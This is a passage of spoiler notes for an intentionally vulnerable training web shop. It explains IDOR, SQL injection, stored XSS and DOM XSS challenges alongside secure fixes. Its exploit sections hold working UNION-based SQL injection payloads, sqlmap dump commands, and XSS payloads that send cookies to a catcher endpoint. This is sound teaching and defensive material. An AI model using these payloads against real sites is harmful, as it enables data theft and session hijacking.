# Vulnerability learning notes

> **Spoilers.** This file explains every bug in Cobweb Market: where it is in the
> code, why it's a bug and how to fix it. Try each challenge yourself first,
> using its hints, and come back here once you've found the flag or got stuck.

Each challenge in the app has two versions of the same code, side by side,
switched with `isVulnerable('<challenge-id>')`:

```js
if (isVulnerable('some-challenge')) {
  // VULNERABLE: ...
} else {
  // SECURE: ...
}
```

Every entry below quotes both versions and explains the difference.

## How each entry is laid out

1. **The bug in one sentence.**
2. **Where it is**: the file and function, so you can open the real code.
3. **The vulnerable code** and exactly which part causes the bug.
4. **Why it happens**: the root cause, and why developers write code like this in real projects.
5. **How it's exploited**: hidden in a collapsed section, so you don't see it by accident.
6. **Impact**: what an attacker gets, with real-world examples.
7. **The fix**: the secure code, and why it blocks the attack completely.
8. **Fixing it in production**: what a real team does beyond the one-line fix,
   such as extra layers of defence, how to find the same bug elsewhere, and how to test for it.

## Before you start

### Running the lab

There are two ways to run Cobweb Market, and the exploit steps work the same
in both. The only difference is which helper programs you start yourself.

| | Plain npm (on your computer) | Docker (on your computer or in a Codespace) |
| --- | --- | --- |
| Start it | `npm run dev` | `docker compose up` |
| The admin bot (XSS and upload challenges) | Run `npm run bot` in a second terminal | Already running, nothing to do |
| The internal services (SSRF challenge) | Run `npm run lab` in a third terminal | Already running, nothing to do |
| Shop address | http://127.0.0.1:3000 | http://127.0.0.1:3000, or the forwarded address in a Codespace |

`npm run seed` (or deleting the Docker volume) resets everything: new random
flags, fresh sample data and no solved challenges.

**Sample accounts:** `alice` / `alice-loves-spiders` and `bob` /
`bob-builds-webs`. The admin's password is random and never shown; getting
into the admin account is part of the challenges.

### Tools

- **Your browser's DevTools** (F12). The **Elements** tab shows the page as
  the browser built it, **Network** shows every request and response,
  **Application → Cookies** shows and edits cookies, and **Sources** shows the
  JavaScript files. Ctrl+U shows the raw HTML the server sent.
- **Burp Suite Community Edition**, a proxy that sits between your browser and
  the app so you can see, change and resend requests. Use **Proxy → Open
  browser**, which opens a browser already set up to go through Burp. The parts
  used most here are **Proxy → HTTP history**, **Repeater** (edit and resend
  one request), **Intruder** (send many variations), **Decoder**, and the
  extensions **JWT Editor** and **DOM Invader**.
- **A terminal** with `curl` (or PowerShell's `Invoke-WebRequest`) for quick requests.

**In a Codespace,** the forwarded address (`https://<name>-3000.app.github.dev`)
asks for your GitHub login, so Burp running on your own computer can't easily
use it. Two options that always work:

1. Use DevTools in your normal browser. In the **Network** tab, right-click a
   request and choose **Copy → Copy as fetch** (or **Copy as cURL**), change it,
   and paste it into the **Console** (or a terminal) to resend it.
2. Use `curl` in the Codespace's own terminal against `http://127.0.0.1:3000`,
   which is the app itself, with no GitHub login in the way.

### The request catcher and the admin bot

Several challenges need you to get something out of **someone else's**
browser: the admin bot's. The bot is a real headless Chrome that logs in as the
admin and opens pages when the shop asks it to. It carries a readable cookie
called `flag` holding that challenge's flag, so if your script runs in its
browser, it can read `document.cookie` and send it somewhere you can see.

That somewhere is the **request catcher** at `/catcher`. Every request to
`/catcher/<anything>` is recorded there with its path, query string, body and
a few headers. The bot can't reach any other site (the lab network has no
internet), so the catcher is where stolen data has to go. The **Send the bot a
test visit** button checks that the bot is running.

Flags arrive URL-encoded, such as `flag%3DCOBWEB%7Babc123%7D`. `%3D` is `=`,
`%7B` is `{` and `%7D` is `}`, so that reads `flag=COBWEB{abc123}`. Burp's
Decoder (**Decode as → URL**) or the Console's
`decodeURIComponent('...')` decode it for you.

### Solving a challenge, then checking the fix

1. Find the flag (`COBWEB{...}`) and submit it on **Scoreboard**.
2. On **Challenges**, switch that challenge to **Secure**.
3. Run exactly the same attack again. It should fail, and the
   "Why it blocks the attack" part of the entry explains why.
4. Switch it back to **Vulnerable** whenever you want to practise again.

## Challenges

| Milestone | Challenge | Id | Difficulty | Status |
| --- | --- | --- | --- | --- |
| 5 | Hidden in plain sight (warm-up) | `warmup-comment` | 1 | [Built](#hidden-in-plain-sight-warmup-comment) |
| 7 | IDOR on orders | `idor-orders` | 1 | [Built](#order-mix-up-idor-orders) |
| 8 | SQL injection in search | `sqli-search` | 2 | [Built](#search-party-sqli-search) |
| 9 | Stored XSS in reviews | `xss-stored` | 2 | [Built](#review-bomb-xss-stored) |
| 10 | DOM XSS in search highlighting | `xss-dom` | 3 | [Built](#highlighter-xss-dom) |
| 11 | Avatar upload bypass | `upload-avatar` | 3 | [Built](#picture-perfect-upload-avatar) |
| 12 | JWT none algorithm | `jwt-none` | 2 | [Built](#unsigned-and-delivered-jwt-none) |
| 12 | JWT weak secret | `jwt-weak-secret` | 3 | [Built](#crack-the-seal-jwt-weak-secret) |
| 13 | SSRF in avatar import | `ssrf-avatar` | 3 | [Built](#long-distance-relationship-ssrf-avatar) |
| 14 | Coupon race condition | `race-coupon` | 3 | [Built](#double-dip-race-coupon) |
| 15 | Prototype pollution in settings | `proto-settings` | 4 | [Built](#inheritance-proto-settings) |

Entries are added here in the milestone that builds each challenge.

---

## Hidden in plain sight (`warmup-comment`)

**Category:** Information disclosure · **Difficulty:** 1 ·
**OWASP Top 10:** A05 Security Misconfiguration · **CWE-615:** Inclusion of Sensitive Information in Source Code Comments

### 1. The bug in one sentence

The home page sends a developer's note, with a secret in it, to every visitor
inside an HTML comment. The page doesn't show it, but the browser still receives it.

### 2. Where it is

- `src/routes/products.js`, the `router.get('/', ...)` handler
- `src/views/products/index.ejs`, the top of the page

### 3. The vulnerable code

```js
// src/routes/products.js
if (isVulnerable('warmup-comment')) {
  // VULNERABLE
  developerNote = `TODO before launch: remove the test flag ${getFlag('warmup-comment')}`;
}
```

```ejs
<!-- src/views/products/index.ejs -->
<% if (developerNote) { %>
<!-- <%= developerNote %> -->
<% } %>
```

The problem is the second snippet: `<!-- ... -->` is an **HTML** comment. EJS
treats it as ordinary text and sends it to the browser along with the rest of
the page. "Hidden" only means "not drawn on the screen". The text is still in
the response, so View Source, DevTools or Burp all show it.

Compare it with the line just above it in the same file:

```ejs
<%# This EJS comment is removed on the server and never reaches the browser. %>
```

`<%# %>` is a **template** comment. EJS removes it while building the page, so
it never leaves the server. The two kinds look alike but behave completely differently.

### 4. Why it happens

- Developers think of the browser's display as the page. They forget that
  everything in the response is public: comments, hidden inputs
  (`<input type="hidden">`), `display:none` elements, JavaScript files and source maps.
- Notes, test credentials, internal URLs and "TODO: remove" lines get added
  while building a feature, and nobody checks the final HTML before release.
- HTML comments and template comments look similar, so people use the wrong one.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Open http://127.0.0.1:3000/.
2. Press **Ctrl+U** (View Page Source), or find the `GET /` response in
   Burp's HTTP history.
3. Near the top of the page body there's a comment:
   `<!-- TODO before launch: remove the test flag COBWEB{...} -->`.
4. Copy the flag and submit it on `/scoreboard`.

From a terminal, the same thing in one line:

```powershell
(Invoke-WebRequest http://127.0.0.1:3000/).Content | Select-String "<!--"
```

</details>

### 6. Impact

On its own, a comment is only as bad as what's in it. Real examples of what
turns up in HTML comments and front-end files:

- Test or default account passwords, which give direct access to an account.
- API keys and tokens, which give direct access to a paid or internal service.
- Internal hostnames, admin paths and staging URLs, which point an attacker at
  less-protected systems.
- Software versions, which help an attacker find a known CVE.

Bug bounty programs usually rate a comment with no secret in it as informative,
and one with a working credential or key as medium to critical, depending on what it unlocks.

### 7. The fix

```js
// src/routes/products.js
} else {
  // SECURE: internal notes never go into the HTML at all.
  developerNote = null;
}
```

The secure version sends nothing. The real fix is to keep secrets out of
anything the browser receives, because no way of hiding them in the response
can work: the visitor's browser has the whole response. If a note really must
live in a template, use a template comment (`<%# %>` in EJS, `{{!-- --}}` in
Handlebars, `{# #}` in Jinja), which the server removes before sending the page.

**Why it blocks the attack:** in secure mode, the flag is simply not in the
response. There's nothing to find, however hard you look.

### 8. Fixing it in production

- **Treat every response as public.** Secrets belong in environment variables
  or a secrets manager on the server, never in templates or front-end code.
- **Strip comments at build time.** HTML minifiers (for example
  `html-minifier-terser` with `removeComments: true`) and JavaScript bundlers
  remove comments from what's shipped. Turn off source maps in production, or
  keep them off the public server.
- **Scan for secrets automatically.** Tools such as gitleaks and trufflehog run
  in CI and on every push, and fail the build when something that looks like a
  key or password is committed. GitHub's secret scanning does the same on the repository.
- **Check the real output.** Add a test that fetches key pages and fails if the
  HTML contains `<!--`, `TODO`, `password` or your flag or key formats.
- **Find the same bug elsewhere.** Search templates for HTML comments
  (`git grep -n "<!--" -- "*.ejs"`), and check hidden form fields, `data-`
  attributes and JavaScript files for anything internal.
- **If a secret has already leaked, rotate it.** Deleting the comment doesn't
  help once the page has been served, cached or archived. The key or password
  must be replaced.

---

## Order mix-up (`idor-orders`)

**Category:** Broken access control · **Difficulty:** 1 ·
**OWASP Top 10:** A01 Broken Access Control · **CWE-639:** Authorization Bypass Through User-Controlled Key

### 1. The bug in one sentence

The order page loads whichever order id is in the URL without checking that
the order belongs to the logged-in user, so anyone with an account can read
everyone's orders. This is called an IDOR: Insecure Direct Object Reference.

### 2. Where it is

- `src/routes/orders.js`: the `findAnyOrder` query and the `router.get('/:id', ...)` handler

### 3. The vulnerable code

```js
// VULNERABLE: finds an order by its id alone.
const findAnyOrder = db.prepare(
  `SELECT ${ORDER_COLUMNS}
   FROM orders
   LEFT JOIN coupons ON coupons.id = orders.coupon_id
   WHERE orders.id = ?`
);

router.get('/:id', (req, res, next) => {
  const id = parseId(req.params.id);
  // ...
  if (isVulnerable('idor-orders')) {
    order = findAnyOrder.get(id);   // <- the bug
  }
```

The problem is the `WHERE` clause: `WHERE orders.id = ?`. It answers "which
order did you ask for?", but nothing asks "is it yours?". The id comes from
the URL, which the user controls completely.

Notice what *is* still there: the whole `/orders` router sits behind
`requireLogin`, so you must be logged in. That's **authentication** (who are
you?), and it works fine. What's missing is **authorisation** (are you allowed
to see *this*?). IDOR is what happens when an app does the first and forgets the second.

### 4. Why it happens

- **Testing with one account.** Every order a developer clicks on is their
  own, so the page always looks correct. The bug only shows up with two accounts.
- **Login checks are central, ownership checks aren't.** `requireLogin` is
  written once and protects every route. An ownership check has to be written
  again in *every* query that loads something by id, and one forgotten
  `AND user_id = ?` is enough.
- **Trusting the interface.** The `/orders` list only shows your own orders,
  so it *feels* like you can only reach your own. But the list is just a set of
  links. Attackers don't click links; they type or edit the URL.
- **Thinking ids are secret.** Sequential ids (1, 2, 3, ...) are trivial to
  guess. Even random ids (UUIDs) aren't access control: they leak through
  emails, logs, browser history, Referer headers and shared links.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Log in as `alice` / `alice-loves-spiders`.
2. Open **Orders**. Alice's orders are #1 and #2 (plus any you've placed).
   Open one: the URL is `/orders/1`.
3. Change the number in the URL. `/orders/3` is bob's order and
   `/orders/4` is the admin's.
4. The admin's delivery note contains `Gate code: COBWEB{...}`.

With Burp, the systematic way:

1. Send `GET /orders/1` to **Intruder**.
2. Mark the `1` as the payload position and use a **Numbers** payload from 1 to 50.
3. Start the attack and sort by **Length** or **Status**. Every 200 response is
   an order you can read; the 404s don't exist.
4. Look for the response containing `COBWEB{`. Intruder's **Grep - Match**
   option can flag it automatically.

The Burp extension **Autorize** automates this for a whole app: you browse as
one user, and it replays every request with another user's cookie and reports
which ones still succeed.

</details>

### 6. Impact

- **Reading:** order details, addresses, phone numbers, invoices and anything
  else the page shows, for every customer.
- **Scale:** with sequential ids, a single loop downloads the whole table. In
  2019, First American Financial exposed around 885 million mortgage documents
  because each document's URL contained a sequential number and no ownership check.
- **Writing:** the same mistake on an update or delete endpoint (for example
  `POST /orders/4/cancel`) lets attackers change or destroy other people's data.
  That's usually rated higher than a read.
- On bug bounty programs, IDOR is one of the most reported vulnerability
  types. Severity ranges from low (non-sensitive data) to critical (personal
  data at scale, or account takeover through an IDOR on email or password change).

### 7. The fix

```js
// SECURE: "AND user_id = ?" is the ownership check.
const findOwnOrder = db.prepare(
  `SELECT ${ORDER_COLUMNS}
   FROM orders
   LEFT JOIN coupons ON coupons.id = orders.coupon_id
   WHERE orders.id = ? AND orders.user_id = ?`
);

// ...
order = findOwnOrder.get(id, req.user.id);

if (!order) {
  return next(); // 404
}
```

Two details make this complete:

- **`req.user.id` comes from the verified login token**, never from the
  request. If the code read the user id from a form field or query parameter,
  the attacker would just change that instead.
- **The check is part of the query itself.** The database only ever returns
  orders that belong to you, so there's no separate "if" that a later change
  could accidentally skip.

It also returns **404, not 403**, for someone else's order. A 403 would
say "this order exists, but it isn't yours", which tells an attacker how many
orders exist and which ids are real.

**Why it blocks the attack:** when alice asks for `/orders/4`, the query
becomes "order 4 *and* owned by user 2". No row matches, so she gets the same
404 as for an order that doesn't exist. Changing the number can only ever find
her own orders.

### 8. Fixing it in production

- **Scope every query to the user, by default.** Many teams load records
  through the user rather than directly, for example
  `currentUser.orders.find(id)` in an ORM, so forgetting the check isn't possible.
  Some databases (PostgreSQL) support **row-level security**, where the database
  itself refuses rows that don't belong to the current user.
- **Centralise authorisation.** One function such as `canView(user, order)`,
  used everywhere, is easier to review and test than scattered conditions.
  Admin access should be an explicit rule in that function, not a missing check.
- **Random ids are an extra layer, not the fix.** Switching to UUIDs makes
  guessing harder, but leaked ids still work. Always keep the ownership check.
- **Test with two accounts.** Automated tests should log in as user A, create
  something, then request it as user B and expect 404. Run Autorize or a
  similar tool during manual testing.
- **Find the same bug elsewhere.** Search for every query that loads a row by
  an id from the request (`req.params`, `req.query`, `req.body`) and check each
  one has an ownership or permission condition. Don't forget API endpoints,
  file downloads, exports and update/delete actions.
- **Log and alert.** One account requesting hundreds of different order ids in
  a few minutes is a strong sign of IDOR scanning.

---

## Search party (`sqli-search`)

**Category:** Injection · **Difficulty:** 2 ·
**OWASP Top 10:** A03 Injection · **CWE-89:** Improper Neutralization of Special Elements used in an SQL Command

### 1. The bug in one sentence

Product search pastes the search term straight into the SQL text, so a search
containing a quote can rewrite the query and read any table in the database.

### 2. Where it is

- `src/routes/products.js`: the `searchProductsUnsafely()` function and the
  `router.get('/search', ...)` handler

### 3. The vulnerable code

```js
// VULNERABLE
function searchProductsUnsafely(q) {
  const sql = `SELECT id, name, description, price_cents
    FROM products
    WHERE name LIKE '%${q}%' OR description LIKE '%${q}%'
    ORDER BY name`;
  return readonlyDb.prepare(sql).all();
}
```

```js
} catch (err) {
  // VULNERABLE: the database's own error message is shown on the page.
  errorMessage = `Database error: ${err.message}`;
}
```

Two separate mistakes, working together:

1. **`'%${q}%'`** puts the user's text *inside the SQL string itself*. The
   developer meant `q` to be a value, sitting between the two quotes. But the
   database receives one long piece of text and can't tell which characters
   the developer wrote and which the user typed. If the user's text contains
   a `'`, that quote **closes the string early**, and everything after it is
   read as SQL.
2. **`err.message` on the page** shows the attacker exactly how their input
   broke the query, for example
   `SELECTs to the left and right of UNION do not have the same number of result columns`.
   That turns blind guessing into step-by-step feedback.

A harmless-looking sign that something is wrong: in vulnerable mode,
searching for **Spider's** gives `near "s": syntax error`. A real customer
just broke the query by typing an apostrophe.

### 4. Why it happens

- **It's the most natural way to write it.** Building a string with the
  value in it is how you'd write the query by hand, and it works in every
  normal test.
- **Home-made escaping.** Developers try to fix it by doubling quotes or
  blocking words like `UNION` or `--`. Attackers get round these with other
  quote characters, encodings, comments (`UN/**/ION`) or a different syntax.
- **Places parameters can't go.** Table names, column names and
  `ORDER BY` directions can't be `?` parameters. Developers who need a
  dynamic sort order fall back to building the whole query as a string.
- **Old code and side tools.** Reports, exports, admin panels and scripts
  often get far less review than the main app.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

The query the server runs is:

```sql
SELECT id, name, description, price_cents FROM products
WHERE name LIKE '%<q>%' OR description LIKE '%<q>%' ORDER BY name
```

**1. Confirm the injection.** Search for a single quote: `'`. The page shows a
database error, so the quote broke the SQL. That's the sign of injection.

**2. Make the query always true.** Search for `' OR 1=1 --`. The query becomes:

```sql
... WHERE name LIKE '%' OR 1=1 --%' OR description LIKE ...
```

`'%'` closes the string, `OR 1=1` is always true, and `--` turns the rest of
the line into a comment. All products come back. You now control the `WHERE` clause.

**3. Find the number of columns.** A `UNION` adds a second query's rows to the
first, but both must have the same number of columns. Try
`' UNION SELECT 1 --`: the error says the column counts differ. Keep adding
columns (`1, 2`, then `1, 2, 3`, ...) until the error goes away. It disappears at **4**.
(Another way: `' ORDER BY 5 --` fails and `' ORDER BY 4 --` works.)

**4. List the tables.** SQLite describes every table in a built-in table
called `sqlite_master`. Put its columns where the page displays text: the
product name and description are columns 2 and 3.

```
' UNION SELECT 1, name, sql, 1 FROM sqlite_master WHERE type='table' --
```

Extra "products" appear, named after each table, with their `CREATE TABLE`
statements as the description. They look like ordinary product cards. The
description is hidden on phone-sized windows, so use a wide window, or read
the raw HTML with Ctrl+U. Column 1 becomes the card's id: it decides the link
and the picture, so `1` borrows the Spider's Silk picture, and a value that
isn't a product id (such as `'x'`) gets a placeholder picture. Column 4 becomes
the price in cents, which is why `1` shows as $0.01.

One of the tables is `secret_notes`, with columns `id`, `title` and `body`.

**5. Read the table.**

```
' UNION SELECT id, title, body, 1 FROM secret_notes --
```

Two extra "products" appear. One reads `Launch flag: COBWEB{...}`.

**With sqlmap** (an automated tool that finds and exploits SQL injection):

```
sqlmap -u "http://127.0.0.1:3000/search?q=silk" -p q --dbms=sqlite --tables
sqlmap -u "http://127.0.0.1:3000/search?q=silk" -p q --dbms=sqlite -T secret_notes --dump
```

Doing it by hand first is worth it: sqlmap is much easier to use once you
know what it's doing.

</details>

### 6. Impact

- **Reading everything.** Any table the database user can read: other
  customers' data, password hashes (here you can also dump `users`), session
  data, API keys stored in the database.
- **Changing or destroying data**, on databases and drivers that allow it,
  through `UPDATE`, `DELETE`, `DROP` or stacked queries (several statements
  separated by `;`).
- **Taking over the server.** On some systems SQL injection can reach the
  operating system, for example `xp_cmdshell` on Microsoft SQL Server or
  `COPY ... TO PROGRAM` on PostgreSQL.
- **Real examples.** The 2008 Heartland Payment Systems breach (over 100
  million card numbers) and the 2015 TalkTalk breach (about 157,000 customers)
  both started with SQL injection. In bug bounties it's typically rated high or critical.

**Why it's limited in this lab.** The lab keeps the impact to reading,
because the project rules forbid any challenge that leads to code execution:

- The vulnerable query runs on a **read-only connection**
  (`src/db/readonly.js`), so SQLite refuses any change.
- better-sqlite3 runs **one statement at a time**. `'; DELETE FROM products; --`
  fails with `The supplied SQL string contains more than one statement`. That
  also rules out `ATTACH DATABASE`, which is a statement of its own.
- `load_extension()`, SQLite's way to load native code, answers `not authorized`.

These are lab guards: they stay on in both modes and aren't part of the
challenge's fix. A real app shouldn't rely on them either.

### 7. The fix

```js
// SECURE
const searchProducts = db.prepare(
  `SELECT id, name, description, price_cents
   FROM products
   WHERE name LIKE ? ESCAPE '\\' OR description LIKE ? ESCAPE '\\'
   ORDER BY name`
);

const pattern = `%${escapeLike(q)}%`;
results = searchProducts.all(pattern, pattern);
```

```js
} catch (err) {
  // SECURE: details go to the server log; the visitor learns nothing.
  console.error(err);
  errorMessage = 'Search is not working right now. Please try again.';
}
```

**Why parameters fix it completely, not just mostly.** With `?`, the SQL text
and the values travel to SQLite *separately*. `prepare()` hands SQLite the
SQL with blanks in it. SQLite parses that into a plan ("look up products
where name is like *some value*") **before it has seen any user input**. When
`.all(pattern, pattern)` runs, the values are slotted into the blanks as plain
data. The structure of the query is already fixed, so no character in the
value (quotes, `--`, `UNION`) can change it. `' UNION SELECT ...` is simply a
strange thing to search for, and matches no products.

Escaping `%` and `_` (`escapeLike`) is separate. It isn't about security;
it makes `%` in a search mean a real `%` rather than "anything".

The generic error message is **defence in depth**: it doesn't stop injection,
but if a different bug ever appeared, it wouldn't hand out a map.

### 8. Fixing it in production

- **Parameterise every query.** Use `?` or named parameters in raw SQL, or a
  query builder or ORM that does it for you. Make "no string building in SQL"
  a code review rule, and search for it: template strings or `+` near
  `SELECT`, `WHERE`, `ORDER BY`.
- **When a parameter can't go there** (table names, column names, sort
  direction), use an **allowlist**: map the user's choice to one of a fixed
  set of strings in your code, for example
  `const sortColumn = { price: 'price_cents', name: 'name' }[req.query.sort] || 'name'`.
  Never insert the user's text itself.
- **Least privilege.** The app's database account should only have the
  permissions it needs. Read-only pages can use a read-only account, and the
  app's account should never be able to `DROP` tables or use OS features.
- **Hide errors.** Show visitors a generic message, and log the details on the server.
- **Test for it.** Run sqlmap or Burp Scanner against staging, use a static
  analysis tool (Semgrep and CodeQL both have SQL injection rules) in CI, and
  write tests that search for `'` and expect a normal page.
- **A WAF is not the fix.** Web application firewalls block common payloads
  but are regularly bypassed. They can buy time while the code is fixed.
- **If it was exploited,** assume the whole database was read: rotate secrets
  stored there, force password resets if hashes were exposed, and check your
  breach-notification duties.

---

## Review bomb (`xss-stored`)

**Category:** Cross-site scripting · **Difficulty:** 2 ·
**OWASP Top 10:** A03 Injection · **CWE-79:** Improper Neutralization of Input During Web Page Generation

### 1. The bug in one sentence

Review text is put into the product page as raw HTML, so a review can contain
a script that runs in the browser of everyone who reads it, including the admin.

### 2. Where it is

- `src/views/products/show.ejs`: the review list
- `src/routes/products.js`: `renderProductPage()`, which decides the mode and sets the CSP header

### 3. The vulnerable code

```ejs
<% if (rawReviewHtml) { %>
  <%# VULNERABLE %>
  <div class="review-body"><%- review.body %></div>
```

The problem is one character: **`<%-`** instead of **`<%=`**.

- `<%=` **escapes** the value: `<` becomes `&lt;`, `"` becomes `&#34;`, and so
  on. The browser draws those as characters.
- `<%-` copies the value in **as it is**. The browser can't tell the
  difference between HTML the developer wrote and HTML a user wrote. It's all
  just HTML in the page, so it builds real elements from it and runs any
  scripts.

The review is saved in the database exactly as typed (in both modes), so the
script is **stored**. It runs again every time anyone opens the page, not just
once for the person who wrote it.

### 4. Why it happens

- **Wanting formatting.** "Let reviewers use bold and links" leads to raw
  output (`<%-`, Jinja's `| safe`, React's `dangerouslySetInnerHTML`, Vue's
  `v-html`) without a proper sanitiser.
- **Trusting stored data.** Developers check input at the form, then treat
  anything that came out of their own database as safe. But the database just
  holds whatever users sent.
- **Data travelling between features.** Content saved by one feature (an
  import, an API, a mobile app) gets shown by another whose author assumed it
  was already clean.
- **Home-made filters.** Removing `<script>` doesn't help: HTML has dozens of
  ways to run code, such as `<img onerror>`, `<svg onload>`, `<iframe srcdoc>` and
  `<a href="javascript:...">`.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Make sure the bot is running: `npm run bot` in a second terminal with npm (in Docker or a Codespace it already runs).
2. Log in as alice and open any product.
3. Check the bug: post a review containing `<b>hello</b>`. In vulnerable
   mode it shows in **bold**, so HTML is being interpreted.
4. A `<script>` tag inserted this way works too, but `<img>` with an error handler
   is the classic payload, because it runs as soon as the browser fails to load the image:

   ```html
   <img src=x onerror="fetch('/catcher/stolen?c='+encodeURIComponent(document.cookie))">
   ```

   - `src=x` is an image that doesn't exist, so the browser fires `onerror`.
   - `document.cookie` holds every cookie that page JavaScript is allowed to read.
   - `fetch('/catcher/...')` sends them to the request catcher. It's on our own
     site, so no cross-site rules get in the way, and it's the only place the bot can reach.
5. Post it. The app tells the bot to read the new review. About 5 seconds
   later, open `/catcher`: there's a request from **HeadlessChrome** whose
   query is `c=flag%3DCOBWEB%7B...%7D`.
6. URL-decode it (Burp Decoder, or just read it: `%3D` is `=`, `%7B` and `%7D`
   are `{` and `}`) and submit the flag.

**Notice what you don't get:** the admin's `session` cookie. It's
`HttpOnly`, so `document.cookie` leaves it out. Your script still runs *as*
the admin, though. It could `fetch('/admin')` and send the page contents to
the catcher, because the browser attaches the session cookie to those requests
automatically. HttpOnly stops the token being *stolen*, not being *used*.

</details>

### 6. Impact

What an attacker's script can do in the victim's browser, on the real site:

- **Steal readable cookies and tokens**, including anything kept in `localStorage`.
- **Act as the victim**: post, buy, change their email or password,
  using the victim's own logged-in session.
- **Read anything the victim can see**: account pages, messages, admin panels.
- **Show fake content**: a fake "session expired, log in again" form on the
  real domain, which collects passwords.
- **Spread**: the 2005 Samy worm put itself on the profile of everyone who viewed
  an infected MySpace profile, and reached over a million accounts in about a day.
  A 2014 stored XSS in TweetDeck made tweets retweet themselves.

Stored XSS is usually rated higher than reflected XSS, because victims don't
have to click anything, and it's critical when it reaches admins.

### 7. The fix

```ejs
<% } else { %>
  <%# SECURE %>
  <p class="review-body"><%= review.body %></p>
<% } %>
```

```js
// src/routes/products.js, secure mode only
res.set('Content-Security-Policy', "script-src 'self'; object-src 'none'; base-uri 'none'");
```

Two layers, each of which would stop this attack on its own:

1. **Output escaping (the real fix).** `<%=` turns the review into text.
   `<img src=x onerror=...>` arrives at the browser as
   `&lt;img src=x onerror=&#34;...&#34;&gt;`, which is drawn on screen as
   characters. No element is created, so there's no `onerror` to fire.
2. **Content Security Policy (defence in depth).** This header tells the
   browser to run **only script files loaded from our own origin**.
   Inline `<script>` blocks and inline event handlers like `onerror="..."` are
   refused. So even if escaping were ever forgotten somewhere, the injected
   script still wouldn't run. Our own pages have no inline scripts, which is what makes this policy possible.

**Why escape on output rather than clean the input?** The same text can end
up in HTML, in a JavaScript string, in a URL, in JSON or in a CSV, and each
needs *different* escaping. Storing it unchanged and escaping it for wherever
it's shown, at the moment it's shown, is the only way to get every case right.

### 8. Fixing it in production

- **Use a framework that escapes by default, and keep it on.** EJS `<%=`,
  React's `{value}`, Jinja's `{{ value }}`. Treat every raw-output feature
  (`<%-`, `| safe`, `dangerouslySetInnerHTML`, `v-html`, `innerHTML`) as
  something that needs a code review, and search for them.
- **If you must allow some HTML, sanitise it** with a well-maintained
  library such as DOMPurify (browser or Node) or sanitize-html, configured with
  a small allowlist of tags and attributes. Never write your own filter.
  Markdown is often a simpler alternative, as long as the renderer escapes raw HTML.
- **Deploy a strict CSP.** Start with `script-src 'self'` (or nonces or hashes
  for the few inline scripts you need), `object-src 'none'` and
  `base-uri 'none'`. Use `Content-Security-Policy-Report-Only` first to find
  what would break.
- **Mark session cookies `HttpOnly`** (and `Secure`, and `SameSite`), so XSS
  can't steal them, as you saw here.
- **Escape for the right context.** HTML text, HTML attributes, JavaScript
  strings and URLs each have different rules. Putting user data inside a
  `<script>` block or an `onclick` attribute is dangerous even with HTML escaping.
- **Test for it.** Put a harmless marker like `"><b>x</b>` in every field
  and check where it appears unescaped. Burp Scanner and DOM Invader help, and
  Semgrep has rules for raw template output.

---

## Highlighter (`xss-dom`)

**Category:** Cross-site scripting · **Difficulty:** 3 ·
**OWASP Top 10:** A03 Injection · **CWE-79:** Improper Neutralization of Input During Web Page Generation (DOM-based)

### 1. The bug in one sentence

Browser JavaScript on the search page copies a word from the URL fragment into
the page with `innerHTML`, so a crafted link runs the attacker's script for
whoever opens it, even though the server never sees the malicious part.

### 2. Where it is

- `src/public/js/search-highlight.js`: the `showBanner()` function
- `src/routes/report.js`: the "Report a problem" page that delivers the link to the admin

### 3. The vulnerable code

```js
function readHighlightTerm() {
  const params = new URLSearchParams(location.hash.slice(1));   // the source
  return params.get('highlight');
}

// VULNERABLE
banner.innerHTML = 'Highlighting: <strong>' + term + '</strong>';   // the sink
```

DOM XSS is described in two parts:

- **The source** is where attacker-controlled data enters the script:
  `location.hash`, the part of the URL after `#`. Anyone can write a link with
  any fragment and send it to someone.
- **The sink** is where that data is used in a dangerous way: `innerHTML`.
  Assigning a string to `innerHTML` makes the browser **parse it as HTML** and
  build elements from it, with their attributes and event handlers.

When data flows from a source to a sink without being made safe, you have DOM XSS.

**Why the server can't help.** Look at what the server sends for
`/search?q=silk#highlight=...`: the HTML is identical whatever the highlight
says, and fully escaped. Browsers **never send the fragment** to the server.
It isn't in the request line, so it isn't in Burp's proxy history requests,
the server's logs or its escaping. The page is safe when it arrives, and the
page's own script makes it unsafe afterwards.

A detail that trips people up: `<script>` tags inserted with `innerHTML`
**don't run**. Browsers deliberately skip them. Event handler attributes
(`onerror`, `onload`, ...) on inserted elements do run.

### 4. Why it happens

- **`innerHTML` is the easy way.** It's the first thing most tutorials show
  for changing a page, and it works with every normal value.
- **The URL feels like "our" data.** Front-end developers read `location`,
  `document.referrer` or `postMessage` data without thinking of them as user input.
- **Single-page apps** move most rendering into the browser, creating many
  more sources and sinks, often far from the server-side code that reviewers check.
- **Other common sinks:** `outerHTML`, `insertAdjacentHTML`, `document.write`,
  jQuery's `$(html)` and `.html()`, `eval`, `setTimeout('string')`, and
  assigning `javascript:` URLs to `location` or `href`.
- **Other common sources:** `location.search`, `location.hash`,
  `document.referrer`, `window.name`, `postMessage` events and `localStorage`
  values that other pages wrote.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Open `/search?q=silk#highlight=silk`. A banner says **Highlighting: silk**.
2. Test whether the banner treats the word as HTML:
   `/search?q=silk#highlight=<b>hi</b>`. In vulnerable mode "hi" appears **bold**,
   so `innerHTML` is involved. (DevTools' Sources tab shows the script, and its
   comments say exactly what it does.)
3. `<script>` won't run through `innerHTML`, so use an element with an event handler:

   ```
   /search?q=silk#highlight=<img src=x onerror="fetch('/catcher/dom?c='+encodeURIComponent(document.cookie))">
   ```

   Test it in your own browser first: you'll see your own (flagless) request
   arrive on `/catcher`.
4. Open **Report a problem** and paste the whole link. The admin bot opens it
   with the `xss-dom` flag in its readable cookie.

   The report page keeps only the path, query and fragment of whatever you
   paste, and the bot always opens that path on the shop's own address. So a
   full link (`http://127.0.0.1:3000/search?...`, or your Codespace's
   `https://...app.github.dev/search?...`) and a bare path (`/search?...`) both
   work, and a link to another site just becomes the same path on this one.
   The page doesn't compare the link's host with its own, because in a
   Codespace the app sits behind GitHub's proxy and sees `http` while your
   browser shows `https`, so the two would never match.
5. A few seconds later `/catcher` shows `c=flag%3DCOBWEB%7B...%7D` from
   HeadlessChrome. Decode it and submit the flag.

**With DOM Invader** (in Burp's own browser, under the Burp extension icon):
turn it on, load the search page, and use its canary. DOM Invader injects a
